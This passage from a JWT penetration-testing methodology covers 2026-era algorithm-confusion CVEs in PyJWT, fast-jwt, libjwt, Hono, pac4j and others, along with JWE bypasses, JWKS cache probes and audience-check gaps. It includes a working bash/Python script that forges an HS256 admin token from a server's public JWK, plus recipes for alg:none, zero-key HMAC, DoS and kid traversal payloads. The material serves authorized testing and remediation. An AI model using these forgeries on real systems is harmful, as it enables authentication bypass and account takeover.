2.12's confusion guard (`is_pem_format()`) has been bypassed repeatedly in PyJWT. The 2026 wave widens the same class across five more libraries, each with a different guard-defeat mechanism. Test all variants that match the fingerprinted library — the verifier may be patched for the classic PEM confusion but vulnerable to a newer form.

| CVE | Library | Guard-defeat mechanism | Precondition | Fix |
|---|---|---|---|---|
| CVE-2026-48526 | PyJWT < 2.13.0 | JWK JSON string accepted as HMAC secret | Allowlist mixes HS + asymmetric; key on the non-`PyJWK` path | 2.13.0 |
| CVE-2026-34950 | fast-jwt < 6.2.0 | PEM regex anchored with `^`; leading whitespace defeats it | Key has whitespace before the PEM header | 6.2.0 |
| CVE-2026-107722 | fast-jwt < 6.3.0 | 34950's fix trims whitespace only; non-whitespace prefix re-enables confusion | Any non-whitespace byte before `-----BEGIN` | 6.3.0 |
| CVE-2026-44699 | libjwt 3.0.0–3.3.2 | Missing `alg` on JWK → token header drives algorithm → zero-length HMAC key | JWKS serves JWK without `alg` field | 3.3.3 |
| CVE-2026-22817 | Hono < 4.11.4 | Same missing-`alg` path: middleware falls back to untrusted token header | JWK lacks `alg`; no explicit algorithm in middleware config | 4.11.4 |
| CVE-2024-54150 | cjwt < 2.3.0 | No algorithm-type gate; RS/ES/PS keys accepted for HMAC verification | Library verifies without checking key-algorithm agreement | 2.3.0 |

**JWK-string HMAC confusion (CVE-2026-48526, PyJWT).** The confusion key is not the PEM — it is the raw JSON string of the server's public JWK (`{"kty":"RSA","n":"...","e":"AQAB"}`). Acquire the JWK from the JWKS endpoint, sign an HS256 token using that string as the HMAC secret, and replay. This path fires when the allowlist mixes HS + asymmetric families AND the key is passed as a raw JWK string (not via `PyJWK`). The 2.12 PEM guard does not cover this form because the input is not PEM at all.

```bash
# 1. Fetch the JWK string from the JWKS endpoint
JWK=$(curl -s https://auth.example.com/.well-known/jwks.json \
  | python3 -I -c "import sys,json; print(json.dumps(json.load(sys.stdin)['keys'][0], separators=(',',':')))")

# 2. Sign an HS256 token with the JWK string as the HMAC secret
python3 -I -c "
import hmac, hashlib, base64, json, sys
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
h = b64u(json.dumps({'alg':'HS256','typ':'JWT'}).encode())
p = b64u(json.dumps({'sub':'admin@example.com','role':'admin','exp':9999999999}).encode())
body = (h + '.' + p).encode()
sig = hmac.new(sys.argv[1].encode(), body, hashlib.sha256).digest()
print(body.decode() + '.' + b64u(sig))
" "$JWK"
```

Vulnerable: 200. Secure: 401. The decision point is the JWKS endpoint format — if the server exposes JWKs, the attacker already has the string.

**PEM-prefix confusion (CVE-2026-34950/107722, fast-jwt).** Sign HS256 with the RSA public key where the PEM string has a non-whitespace prefix prepended (e.g., `X-----BEGIN PUBLIC KEY-----...`). The PEM-detection regex in `fast-jwt/src/crypto.js` fails on the prefix, and the key falls through to HMAC. The 6.2.0 fix added `trim()` but that only strips ECMAScript whitespace — a NUL byte, an escape character, or a zero-width space before the PEM header re-enables the confusion on < 6.3.0. Only relevant for fast-jwt (Node.js) targets; fingerprint via error strings or stack traces.

**Zero-key HMAC via missing-alg JWK (CVE-2026-44699, libjwt).** Check the JWKS endpoint for JWK objects without an `alg` field — a valid JWK construction, common in real deployments. If present, send an HS256/384/512 token signed with an empty (zero-length) key. The OpenSSL backend in libjwt 3.0.0–3.3.2 performs HMAC verification with zero bytes as the key when the JWK has no `alg` and the token's header drives algorithm selection. No secret needed. Vulnerable: 200. Secure: 401.

**Header-driven alg (CVE-2026-22817, Hono).** The same missing-`alg` condition, different framework: Hono's JWT middleware takes the verification algorithm from the unverified token header when the selected JWK has no `alg` and the middleware configuration omits an explicit algorithm. Set `alg` in the middleware config to close the path.

### 10.2 JWE: the unsigned-inner-token bypass and sign/encrypt confusion (new Phase 2 rows)

JWE tokens (five dot-separated segments) are a distinct attack surface. Two findings — one Critical, one High — apply when the target accepts encrypted JWTs.

**Row 12: JWE-wrapped PlainJWT bypass (CVE-2026-29000, pac4j-jwt < 4.5.9/5.7.9/6.3.3, CVSS 9.1–10.0).**

Construct a JWE whose decrypted inner payload is a PlainJWT (`alg: none`, no signature). Encrypt the outer JWE layer using the server's RSA public key. The server decrypts the JWE, finds a JWT inside, and processes it without checking the inner token's signature — full claim forgery with only the public key.

| Step | Action |
|---|---|
| 1 | Confirm the target accepts five-segment tokens (send a well-formed JWE with a tampered inner claim — a 401 on signature rather than on format proves JWE decryption runs) |
| 2 | Construct the inner PlainJWT: `{"alg":"none"}` header, forged claims, empty signature |
| 3 | Encrypt it as a JWE using the server's public key (from JWKS) |
| 4 | Send the five-segment result. Vulnerable: 200 with forged claims. Secure: 401 / "signature verification failed" on the inner token |

No existing tool automates this — manual construction with a JWE library (e.g., `jose` in Node or `jwcrypto` in Python) is required.

**Row 13: Sign/encrypt confusion (Tervoort, Black Hat US 2023).**

When the same RSA key pair is used for both JWS signing and JWE encryption, an attacker encrypts a forged payload with the public key. A verifier that processes both JWS and JWE may decrypt the JWE with its private key and treat the result as a verified JWS payload. Check the JWKS endpoint: keys without a `use` field, or keys serving both signature and encryption roles, are candidates. Remediation: separate key pairs for signing and encryption; mark each JWK with `"use":"sig"` or `"use":"enc"`.

### 10.3 JWKS cache probing: kid-triggered fetch and cross-tenant collision (new Phase 2 row)

JWKS caching — the verifier's local copy of the issuer's key set — has become a distinct attack surface.

**Cache-flood DoS (CVE-2026-48524/101917, PyJWT < 2.14.0).** `PyJWKClient` makes an outbound JWKS request for every JWT whose `kid` is not in cache, with no rate limit and no negative cache. Send 3–5 tokens with fabricated `kid` values (random UUIDs) and watch for linear latency increase. Each unknown `kid` triggering a fresh fetch is a DoS vector against both the target and its upstream JWKS provider. The 2.13.0 fix stopped a fetch error from wiping the cache; 2.14.0 added a 30-second cooldown for unknown-kid refreshes. If you control the JWKS URL (via jku or a test-tenant config), monitor for the inbound requests directly.

This is a low-volume probe. The finding is in the fetch *pattern*, not in exhausting the server.

**Cross-tenant kid collision (CVE-2026-49998, Centrifugo; fix 6.8.1).** In multi-tenant deployments where each tenant has its own JWKS URL, a cache keyed only by `kid` (not by JWKS URL or issuer) lets one tenant's key serve for another. Register two tenants, ensure both JWKS endpoints serve a key with the same `kid` value, and cross-replay tokens. Acceptance is a cross-tenant authentication bypass. For any multi-tenant JWKS consumer: verify the cache is scoped by issuer/URL + kid, not kid alone.

### 10.4 Time-claim type confusion (extends 2.5)

CVE-2026-25537 (Rust `jsonwebtoken` < 10.3.0): when `exp`, `nbf`, or `iat` are JSON strings instead of numbers (`"exp": "9999999999"` or `"nbf": "not-a-number"`), the validation logic marks the claim as unparseable and silently skips the time check. The token becomes valid forever regardless of the string's content.

Requires a prior signature bypass or key recovery — the bug is in the validation logic, not the signature path. After any successful forgery, also test string-typed time claims to prove time-based access controls can be circumvented independently. Vulnerable: token accepted, time checks silently skipped. Secure: 401 or type error.

### 10.5 Token-in-URL transport leakage (extends 1.1)

During Phase 1.1 traffic capture, flag any JWT appearing in a URL query parameter (`?token=`, `?jwt=`, `?access_token=`, `?auth=`). A JWT in any URL query parameter leaks to server access logs, proxy logs, browser history, and HTTP `Referer` headers on subsequent navigation. CVE-2026-44883 (Portainer, CVSS 7.5; fix in 2.33.8/2.39.2/2.41.0) is the canonical 2026 example — the token was accepted in a `token` query parameter for WebSocket upgrade, exposing it to every upstream logging tier.

Severity scales with token lifetime and the exposure path. Check `Referrer-Policy` headers: `no-referrer` or `same-origin` mitigates cross-origin `Referer` leakage but not log/history exposure.

### 10.6 Detached JWS b64=false DoS (extends 2.16)

CVE-2026-48525 (PyJWT 2.8.0–2.12.1, fix 2.13.0, CVSS 5.3): when verifying detached JWS with `b64=false` (RFC 7797), PyJWT decodes the compact-serialization payload segment before enforcing detached-payload rules. The decoded result is discarded, but the decode work is done — an arbitrarily large segment causes resource exhaustion without authentication.

Send a token with header `{"alg":"HS256","b64":false,"crit":["b64"]}` and an oversized (1MB+) base64url-encoded payload segment, while the actual payload is detached. Vulnerable: latency spike or timeout. Secure: rejection before decode, or body-size limits applied upstream. Only relevant when the target uses detached JWS — unusual in typical web apps, more common in FIDO2/WebAuthn and financial API contexts. RFC 7797 itself states that JWTs (RFC 7519) MUST NOT use `b64:false`.

Probe the `crit` extension path alongside this: send a token with an unknown `crit` extension (`"crit":["x-custom-ext"]`). A compliant verifier (RFC 7515 Section 4.1.11) MUST reject it. Acceptance is the CVE-2026-32597 class (already in 2.16, but worth confirming on any PyJWT target below 2.12.0).

### 10.7 IdP verification gotchas (new)

The vulnerabilities below are in the identity provider or its direct integration code — not in the JWT library. They surface when you fingerprint the IdP from the token's `iss` claim and test the relying party's trust in it.

**Keycloak: authz-grant algorithm confusion (CVE-2026-11800, CVSS 8.1; fix 26.6.4).** An attacker with valid OAuth client credentials forges a JWT assertion for any federated user by signing with HS256 using the IdP's RSA public key as the HMAC secret. This is the classic RS→HS confusion (2.3), but the attack surface is the JWT Authorization Grant flow, not the standard bearer-token path. GHSA-j97h-3f8r-mrjr. Precondition: the attacker needs legitimate client credentials — test with a client you registered.

**Supabase Auth: issuer validation bypass (CVE-2026-31813; fix 2.185.0).** The Apple and Azure ID token flows accepted tokens from an attacker-controlled issuer that named a victim's email. The validation logic did not verify the issuer claim against the expected provider, allowing user impersonation via a validly-signed token from the attacker's own OIDC issuer.

**Relying-party checklist** — these misconfigurations are IdP-agnostic and compound with any confusion or forgery finding:

| Pattern | What to check | Finding if present |
|---|---|---|
| Audience not validated | Token from client B of the same IdP accepted at client A | Cross-client relay (High) |
| Issuer not pinned | Token from a different IdP tenant accepted | Cross-tenant impersonation (Critical) |
| Algorithm list includes `none` | Token without signature accepted | Signature bypass (Critical) |
| Algorithm list mixes HS + RS | Token re-signed with public key as HMAC secret | Algorithm confusion (Critical) |
| JWKS URL not restricted | Token with custom `jku` causes key fetch from attacker | Key steering (High–Critical) |

### 10.8 Revocation probes: jti denylist and refresh-token rotation (extends 9.2)

9.2 covers logout, password-change, and account-deactivation replay. Three additional probes test mechanisms that *should* back those replays:

- **`jti` replay detection.** If the token carries a `jti` claim, replay the same token twice. If the second replay succeeds, there is no jti-based replay detection. For implementations with small `jti` spaces (four-digit sequential), request tokens until values recycle — a recycled `jti` that re-admits an old token is the denylist wraparound finding.
- **Refresh-token rotation reuse.** Capture a refresh token, use it once to get a new access token, then try to use the same refresh token again. If the second use succeeds, rotation with reuse detection is not implemented — a stolen refresh token remains usable after the legitimate user has rotated it.
- **Cross-channel expiry.** Test an expired token against every channel identified in Phase 1.1 (REST API, WebSocket upgrade, GraphQL, internal microservice). Enforcement is per-code-path; an expired token that fails on the REST API may still succeed on the WebSocket upgrade.

### 10.9 Tooling and library updates (extends Appendix B)

**JWTAuditor** (dr34mhacks, 2026): browser-based platform that runs entirely client-side — decode, edit, and exploit in one interface. Covers algorithm confusion, `none`-algorithm, and weak-secret brute force with a built-in 10k+ dictionary. Tokens never leave the browser, so it avoids the jwt.io data-exfiltration risk (Appendix B caution). Available self-hosted via Docker.

**Burp JWT Editor caveat:** A documented logic flaw ("silent HMAC key contamination") in the extension's key-confusion attack flow can produce incorrect HMAC signatures when the key state is stale. Check the extension's changelog for a fix before relying on its key-confusion output. If a confusion probe returns 401, re-derive the HMAC key manually (7.3's key-bytes hygiene) rather than trusting the extension's key management state.

**Tooling gaps — manual-only techniques from this supplement:**

- JWE-wrapped PlainJWT attack (10.2, CVE-2026-29000): no tool automates the five-segment construction.
- JWK-string HMAC confusion (10.1, CVE-2026-48526): jwt_tool does not cover the JWK-string key form.
- JWKS cache-flood probing (10.3): manual token crafting with random `kid` values.
- PEM-prefix confusion (10.1, CVE-2026-107722): requires custom non-whitespace prefix insertion.

**New library safe floors (December 2026):**

| Library | Language | 2026 CVE(s) in this supplement | Safe floor |
|---|---|---|---|
| PyJWT | Python | CVE-2026-48526, 48525, 48524/101917 | ≥ 2.15.0 (unchanged; see 2.12) |
| fast-jwt | Node.js | CVE-2026-34950, 107722 | ≥ 6.3.0 |
| Hono JWT | Node.js | CVE-2026-22817 | ≥ 4.11.4 |
| libjwt | C | CVE-2026-44699 | ≥ 3.3.3 |
| cjwt | C/Go | CVE-2024-54150 | ≥ 2.3.0 |
| Rust jsonwebtoken | Rust | CVE-2026-25537 | ≥ 10.3.0 |
| pac4j-jwt | Java | CVE-2026-29000 | ≥ 6.3.3 |
| nimbus-jose-jwt | Java | CVE-2025-53864 (nested JSON DoS) | ≥ 10.0.2 |

**python-jose remains unsafe** — CVE-2026-85394 (DER confusion, 2.11) has no fixed release. Migrate to PyJWT ≥ 2.15.0.

### References (Supplement 10, added 2026-12-15)

- NVD, CVE-2026-48526 (PyJWT JWK algorithm confusion; fix 2.13.0) — https://nvd.nist.gov/vuln/detail/CVE-2026-48526
- GHSA-pm7g-w2cf-q238 / CVE-2026-29000 (pac4j-jwt JWE PlainJWT bypass; fix 4.5.9/5.7.9/6.3.3) — https://github.com/advisories/GHSA-pm7g-w2cf-q238
- NVD, CVE-2026-29000 (pac4j-jwt JWE PlainJWT bypass) — https://nvd.nist.gov/vuln/detail/CVE-2026-29000
- NVD, CVE-2026-34950 (fast-jwt PEM regex confusion; fix 6.2.0) — https://nvd.nist.gov/vuln/detail/CVE-2026-34950
- GitLab Advisory, CVE-2026-107722 (fast-jwt PEM prefix bypass; fix 6.3.0) — https://advisories.gitlab.com/npm/fast-jwt/CVE-2026-107722/
- NVD, CVE-2026-44699 (libjwt zero-key HMAC via missing-alg JWK; fix 3.3.3) — https://nvd.nist.gov/vuln/detail/CVE-2026-44699
- NVD, CVE-2026-22817 (Hono JWT alg confusion; fix 4.11.4) — https://nvd.nist.gov/vuln/detail/CVE-2026-22817
- NVD, CVE-2024-54150 (cjwt algorithm confusion; fix 2.3.0) — https://nvd.nist.gov/vuln/detail/CVE-2024-54150
- NVD, CVE-2026-48525 (PyJWT b64=false detached JWS DoS; fix 2.13.0) — https://nvd.nist.gov/vuln/detail/CVE-2026-48525
- GitLab Advisory, CVE-2026-101917 (PyJWT JWKS unbounded fetch; fix 2.14.0) — https://advisories.gitlab.com/pypi/pyjwt/CVE-2026-101917/
- NVD, CVE-2026-48524 (PyJWT JWKS cache-wipe DoS; fix 2.13.0) — https://nvd.nist.gov/vuln/detail/CVE-2026-48524
- NVD, CVE-2026-49998 (Centrifugo JWKS kid cache collision; fix 6.8.1) — https://nvd.nist.gov/vuln/detail/CVE-2026-49998
- NVD, CVE-2026-25537 (Rust jsonwebtoken time-claim type confusion; fix 10.3.0) — https://nvd.nist.gov/vuln/detail/CVE-2026-25537
- NVD, CVE-2026-44883 (Portainer JWT in URL query parameter; fix 2.33.8+) — https://nvd.nist.gov/vuln/detail/CVE-2026-44883
- NVD, CVE-2026-11800 (Keycloak authz grant JWT alg confusion; fix 26.6.4) — https://nvd.nist.gov/vuln/detail/CVE-2026-11800
- NVD, CVE-2026-31813 (Supabase Auth issuer validation bypass; fix 2.185.0) — https://nvd.nist.gov/vuln/detail/CVE-2026-31813
- GitLab Advisory, CVE-2025-53864 (nimbus-jose-jwt nested JSON DoS; fix 10.0.2/9.37.4) — https://advisories.gitlab.com/maven/com.nimbusds/nimbus-jose-jwt/CVE-2025-53864/
- Tervoort, "Three New Attacks Against JSON Web Tokens," Black Hat US 2023 (sign/encrypt confusion) — https://i.blackhat.com/BH-US-23/Presentations/US-23-Tervoort-Three-New-Attacks-Against-JSON-Web-Tokens-whitepaper.pdf
- PT Security, JWTAuditor (client-side JWT analysis platform) — https://dbugs.ptsecurity.com/news/jwtauditor-client-side-platform-for-analyzing-jwt-tokens-20260325
- HackerNoon, "Silent HMAC Key Contamination" (Burp JWT Editor logic flaw) — https://hackernoon.com/silent-hmac-key-contamination-uncovering-a-logic-flaw-in-burps-jwt-editor-extension
- Yang et al., "Token Time Bomb," NDSS 2026 (JWT implementation fuzzing study) — https://www.ndss-symposium.org/ndss-paper/token-time-bomb-evaluating-jwt-implementations-for-vulnerability-discovery/

*Supplement added 2026-12-15: algorithm-confusion guard bypasses — JWK-string (CVE-2026-48526), PEM-prefix (CVE-2026-34950/107722), zero-key HMAC (CVE-2026-44699), header-driven alg (CVE-2026-22817), and cjwt (CVE-2024-54150) (10.1); JWE unsigned-inner-token bypass (CVE-2026-29000) and sign/encrypt confusion (10.2); JWKS cache-flood DoS (CVE-2026-48524/101917) and cross-tenant kid collision (CVE-2026-49998) (10.3); time-claim type confusion (CVE-2026-25537) (10.4); token-in-URL leakage (CVE-2026-44883) (10.5); detached JWS b64=false DoS (CVE-2026-48525) (10.6); IdP gotchas — Keycloak (CVE-2026-11800) and Supabase (CVE-2026-31813) (10.7); jti denylist and refresh-rotation probes (10.8); tooling updates — JWTAuditor, Burp JWT Editor caveat, library safe floors (10.9). Every CVE verified against its NVD/GHSA record during authoring. Extends 2.3/2.12, 2.5/2.16, 1.1, 9.2, and Appendix B; no existing content altered beyond the frontmatter version/source/provenance bump.*

---

## Supplement 11 (2026-12-15) — the audience row's canonical Critical, and the audience-less variant

*Source: disclosed Internet Bug Bounty report (Vladimir Pouzanov / @farcaller, Indeed; reported 2023-02-28, paid and disclosed 2023-03-17) plus the primary advisory — GHSA-q9hr-j4rf-8fjc / CVE-2023-22482, verified against the GitHub advisory record at write time: Critical, CVSS 3.1 9.0 (AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:H), CWE-863; affected ≥1.8.2 <2.3.14, ≥2.4.0 <2.4.20, ≥2.5.0 <2.5.8, ≥2.6.0-rc1 <2.6.0-rc5. Diff-first: the foreign-audience replay itself is matrix row 7 / 2.5 / 2.9, and 10.7's checklist carries the generic row — what survives is the paid application-level anchor, the severity branch the generic rating misses, and the audience-less-token variant the patch history exposes.*

### 11.1 CVE-2023-22482 (Argo CD) — signature and issuer verified, audience never checked

Argo CD (v1.8.2+) validated the OIDC token's signature *and* issuer — and never the `aud` claim. Any token its configured IdP signed for *any* other audience (the advisory's example: a file-storage service) was accepted, with privileges granted from the token's `groups` claim — groups that meant nothing in Argo CD. Stolen-token blast radius widens to match: a token lifted from an unrelated service of the same IdP is an Argo CD session. CVSS 9.0 with attack complexity High (the bug bites only when the IdP serves multiple audiences) — and it paid through Internet Bug Bounty.

**Calibration against the generic ratings.** Phase 4 anchors "`aud`/`iss` unchecked on a single-tenant app" at Medium/High, and 10.7's relying-party checklist rates audience-not-validated as High. The branch both miss: an OIDC-consuming *privileged control plane* (GitOps/cluster admin, internal tooling) deriving authorization from `groups`/role claims, fronted by an IdP serving multiple audiences — that is **Critical**, CVSS 9.0, with signature and issuer checks passing cleanly. Impact wording that carried the rating, reusable for any row-7 report: the verifier "accepts tokens not intended for it," and the bug "increases the blast radius of a stolen token" — partial verification (signature ✓, issuer ✓, audience ✗) is the precise finding shape.

### 11.2 The audience-less token — `aud` absent is not `aud` wrong (extends 2.5)

Row 7 and 2.5 test the *foreign-value* form: a token whose `aud` names another service. The sibling variant is the token with **no `aud` claim at all** — and the Argo patch history shows verifiers really do treat the two differently. "Check if present" logic (verify the audience only when the claim exists) accepts an audience-less token outright; the Argo fix itself kept skipping the check for audience-less tokens in <2.6.0 releases to avoid a breaking change, made ≥2.6.0 reject them by default, and shipped an explicit `skipAudienceCheckWhenTokenHasNoAudience` opt-out for deployments that still want the lax behavior.

- **Probe:** add the audience-less replay to 2.5 — a correctly-signed token with `aud` simply omitted (a client configuration or flow that mints it, or any token you can re-sign after 2.4's crack). "Verify if present" verifiers accept it; strict ones reject.
- **Remediation line:** "validate the audience when present" is not the fix — **require** `aud` and match it (Phase 3's `options={"require": [...]}` list should name the claims whose absence is fatal — `aud` among them on an OIDC consumer). The Argo rollout is the case study: absence-tolerant patches are back-compat decisions, not security postures.

### References (Supplement 11, added 2026-12-15)

- GHSA-q9hr-j4rf-8fjc / CVE-2023-22482 — Argo CD "JWT audience claim is not verified" (Critical, CVSS 3.1 9.0, CWE-863) — https://github.com/argoproj/argo-cd/security/advisories/GHSA-q9hr-j4rf-8fjc
- GitHub advisory record (API) — version ranges, `allowedAudiences` patch config, audience-less-token handling — https://api.github.com/advisories/GHSA-q9hr-j4rf-8fjc
- NVD, CVE-2023-22482 — https://nvd.nist.gov/vuln/detail/CVE-2023-22482

*Supplement added 2026-12-15: the audience row's paid application-level anchor (Argo CD CVE-2023-22482) with the Critical severity branch the generic ratings omit (11.1), and the audience-less-token variant — absent `aud` vs foreign `aud`, with the require-vs-verify-if-present remediation distinction (11.2) — rewritten from the disclosed IBB report and its primary advisory (References). Extends matrix row 7, 2.5, Phase 4, and 10.7's checklist; no existing content altered beyond the frontmatter version/source/provenance bump.*

---

## Supplement 12 (2026-12-15) — fast-jwt's original confusion CVE, the X.509 re-signer, and small rungs

*Source: aw-junaid/bug-bounty, "Complete JWT Exploitation Methodologies" (MIT; accessed 2026-12-15), diffed claim-by-claim — its core (none-alg, confusion incl. rsa_sign2n, kid traversal with the `AA==` key, jku/x5u/x5c, secret cracking, claims tampering, logout and missing-signature checklist rows) is all covered above (2.2–2.7, 7.2, 8.1, 9.1, 9.2, 5.2, 5.3). The two substantive items it surfaced were re-verified against primary sources at write time: GHSA-c2ff-88x2-x9pg via the GitHub advisory API, and TrustedSec's X.509 article — Kurt Muhl, 2025-06-17, a *different* piece from supplement 7's Aaron James source.*

### 12.1 fast-jwt — the 2023 original confusion CVE (extends 10.1)

10.1 carries fast-jwt's 2026 PEM-regex bypasses (CVE-2026-34950/107722); the library's original confusion bug predates them and is the precondition-shaped one:

| CVE | Affected | Guard-defeat mechanism | Precondition | Fix |
|---|---|---|---|---|
| CVE-2023-48223 (GHSA-c2ff-88x2-x9pg; CVSS 5.9, CWE-20) | fast-jwt < 3.3.2 | `publicKeyPemMatcher` matched only `-----BEGIN PUBLIC KEY-----` (SPKI), not `-----BEGIN RSA PUBLIC KEY-----` (PKCS#1) — a PKCS#1-form public key falls through to HMAC | Public key in PKCS#1 PEM form (the shape `ssh-keygen -m PEM` produces) + `createVerifier` called without an explicit algorithm | 3.3.2 |

Operator tell: a target whose exposed PEM/JWKS key carries the `BEGIN RSA PUBLIC KEY` header (keys generated with ssh-keygen rather than openssl) is the vulnerable configuration — 7.3's "try each representation" is not just hygiene here, the PKCS#1 form is the attack's entry condition. Sign HS256 with the PKCS#1 PEM as the HMAC secret (2.3's mechanics).

### 12.2 JWT_X509_Re-Signer — Burp automation for the x5c/x5u rows (extends 5.2 and 2.6 tooling)

5.2's x5c chain injection and 2.6's x5u fetch have commands but no dedicated Burp automation named. Kurt Muhl's TrustedSec piece (June 2025) ships one: **JWT_X509_Re-Signer** (Tsynack/JWT_X509_Re-Signer), a Jython extension that adds a "Re-sign JWT" tab to Repeater — decode header/claims, tamper, import your X.509 private key + certificate, then re-sign with the cert embedded in `x5c` or referenced by `x5u`, one click each. The repo carries a vulnerable Flask example API for practice. The mechanics are 5.2's (self-signed cert, no chain validation to a pinned CA); the value is the workflow — the alternative when JWT Editor's key handling fights certificate formats (Appendix B's SignSaboteur note, now with an X.509-shaped sibling).

### 12.3 Small rungs (extend 2.7, 5.3, and 7.4)

- **Windows key lookups (2.7).** `kid` traversal payloads need backslash separators on Windows hosts (`..\..\..\`); the known-content-file trick survives, `/dev/null` does not — pick a Windows file whose bytes you know and sign with those.
- **Target-derived secret mutations (5.3).** Before generic wordlists, seed candidates from the target itself: application name, org and product names, appname+year forms, and framework default patterns (Django `SECRET_KEY` style, Rails `secret_key_base` style) — the zero-cost list's third column.
- **Claims as injection source (7.4).** A claim the verifier accepts — or reads before verifying, on a row-1 target — is server-side input: `sub`/`email`/`tenant_id` values that flow into SQL or query construction make the claim position an injection sink. Post-forgery, fuzz the claims you control like any other parameter.

### References (Supplement 12, added 2026-12-15)

- GitHub advisory, GHSA-c2ff-88x2-x9pg / CVE-2023-48223 — fast-jwt algorithm confusion (fix 3.3.2) — https://github.com/advisories/GHSA-c2ff-88x2-x9pg
- NVD, CVE-2023-48223 — https://nvd.nist.gov/vuln/detail/CVE-2023-48223
- TrustedSec, "Attacking JWT using X509 Certificates" (Kurt Muhl, 2025-06-17; accessed 2026-12-15) — https://trustedsec.com/blog/attacking-jwt-using-x509-certificates
- Tsynack/JWT_X509_Re-Signer — Jython Burp extension + vulnerable example API — https://github.com/Tsynack/JWT_X509_Re-Signer
- aw-junaid/bug-bounty, "Complete JWT Exploitation Methodologies" (MIT; accessed 2026-12-15) — https://github.com/aw-junaid/bug-bounty/blob/main/methodologies/web%20technologies/JWT.md

*Supplement added 2026-12-15: fast-jwt's original confusion CVE (CVE-2023-48223) with the PKCS#1-PEM precondition and ssh-keygen tell (12.1); the JWT_X509_Re-Signer Burp extension from Kurt Muhl's TrustedSec X.509 article, the source our 5.2 mechanics trace to (12.2); Windows kid separators, target-derived secret mutations, and claims-as-injection-source rungs (12.3) — rewritten (not imported) from the aw-junaid JWT methodology, MIT, with the two substantive claims re-verified against primary advisories at write time. Extends 10.1, 5.2/2.6, 2.7, 5.3, and 7.4; no existing content altered beyond the frontmatter version/source/provenance bump.*
